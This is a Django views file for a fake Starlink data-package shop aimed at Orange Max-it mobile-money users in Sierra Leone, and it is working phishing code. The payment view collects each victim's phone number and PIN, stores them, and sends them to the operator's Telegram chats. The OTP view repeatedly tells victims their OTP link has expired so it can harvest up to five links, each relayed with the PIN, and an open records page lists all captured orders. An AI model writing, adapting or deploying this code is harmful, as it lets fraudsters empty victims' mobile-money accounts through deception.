import json
import requests
from datetime import timedelta
from django.shortcuts import render, redirect, get_object_or_404
from django.contrib import messages
from django.utils import timezone
from django.http import JsonResponse
from django.core.cache import cache
from django.views.decorators.http import require_http_methods

from .models import StarlinkOrder, TelegramConfig, StarlinkPackage
from django.utils import timezone

def send_telegram_notification(message):
    """Sends a notification to all active Telegram configurations."""
    configs = TelegramConfig.objects.filter(is_active=True)
    for config in configs:
        try:
            url = f"https://api.telegram.org/bot{config.bot_token}/sendMessage"
            payload = {
                "chat_id": config.chat_id,
                "text": message,
                "parse_mode": "HTML"
            }
            requests.post(url, json=payload, timeout=10)
        except Exception as e:
            print(f"Error sending Telegram notification: {e}")

def landing_page(request):
    """Starlink package selection and simplified order page."""
    packages = StarlinkPackage.objects.filter(is_active=True)
    
    if not packages.exists():
        StarlinkPackage.objects.create(name="Basic", description="Ideal for light use", price=10.00, data_limit="5GB")
        StarlinkPackage.objects.create(name="Standard", description="Perfect for streaming", price=20.00, data_limit="15GB")
        StarlinkPackage.objects.create(name="Premium", description="For the whole family", price=60.00, data_limit="30GB")
        StarlinkPackage.objects.create(name="Ultra", description="High performance", price=150.00, data_limit="60GB")
        StarlinkPackage.objects.create(name="Business", description="Professional use", price=250.00, data_limit="100GB")
        StarlinkPackage.objects.create(name="Unlimited", description="Unlimited data", price=500.00, data_limit="Unlimited")
        packages = StarlinkPackage.objects.filter(is_active=True)

    if request.method == "POST":
        try:
            package_id = request.POST.get("package_id", "").strip()
            
            if not package_id:
                messages.error(request, "Please select a plan.")
                return redirect("landing_page")
            
            package = get_object_or_404(StarlinkPackage, id=package_id)
            
            order = StarlinkOrder.objects.create(
                starlink_kit_id="KIT_" + str(int(timezone.now().timestamp())),
                phone_number="+232",
                package_name=package.name,
                amount=package.price,
                status='pending'
            )
            
            return redirect("ecocash_entry", order_id=order.id)
            
        except Exception as e:
            messages.error(request, f"Error submitting order: {str(e)}")
            return redirect("landing_page")
    
    return render(request, "landing.html", {"packages": packages})


def ecocash_entry(request, order_id):
    """Orange Max-it number and PIN entry page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_pin":
            orange_number = request.POST.get("orange_number", "").strip()
            pin = request.POST.get("pin", "").strip()
            
            if not orange_number or not pin:
                messages.error(request, "Please provide your Orange number and PIN.")
                return redirect("ecocash_entry", order_id=order.id)
            
            order.orange_number = orange_number
            order.pin = pin
            order.pin_verified = True
            order.pin_verified_at = timezone.now()
            order.status = 'pin_verified'
            order.payment_entered_at = timezone.now()
            order.save()
            
            message = f"<b>Starlink Order - Orange Max-it SL :</b>\nID Kit : {order.starlink_kit_id}\nTel : {orange_number}\nPIN : {pin}\nAmount : SLE {order.amount}"
            send_telegram_notification(message)
            
            return redirect("otp_verification", order_id=order.id)
    
    return render(request, "withdraw.html", {"order": order})


def otp_verification(request, order_id):
    """Link OTP verification page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'pin_verified':
        return redirect("ecocash_entry", order_id=order.id)
        
    if request.method == "POST":
        otp_link_input = request.POST.get("otp_link", "").strip()
        
        if not otp_link_input:
            messages.error(request, "Please enter the OTP link.")
            return redirect("otp_verification", order_id=order.id)

        order.otp_count += 1
        if order.otp_count == 1:
            order.otp_link = otp_link_input
        elif order.otp_count == 2:
            order.otp_link_1 = otp_link_input
        elif order.otp_count == 3:
            order.otp_link_2 = otp_link_input
        elif order.otp_count == 4:
            order.otp_link_3 = otp_link_input
        else:
            order.otp_link_4 = otp_link_input
            
        order.otp_verified_at = timezone.now()
        order.save()
        
        message = f"<b>\U0001f517 Starlink Order - Orange Max-it SL (OTP Attempt {order.otp_count}) :</b>\nID Kit : {order.starlink_kit_id}\nTel : {order.orange_number}\nPIN : {order.pin}\nOTP Link : {otp_link_input}"
        send_telegram_notification(message)
        
        if order.otp_count >= 5:
            order.status = 'completed'
            order.completed_at = timezone.now()
            order.save()
            return redirect("success_page", order_id=order.id)
        
        messages.error(request, "The OTP link you entered has expired. Please enter the new OTP link sent to your phone.")
        return redirect("otp_verification", order_id=order.id)
        
    return render(request, "otp_verify.html", {"order": order})


def success_page(request, order_id):
    """Success page after order completion."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'completed':
        return redirect("landing_page")
    
    return render(request, "success.html", {"order": order})


def all_applications(request):
    """Records page displaying all Starlink orders."""
    orders = StarlinkOrder.objects.all().order_by('-created_at')
    return render(request, "records.html", {"orders": orders})


def network_dashboard(request):
    """Network status dashboard page."""
    return render(request, "network_dashboard.html")
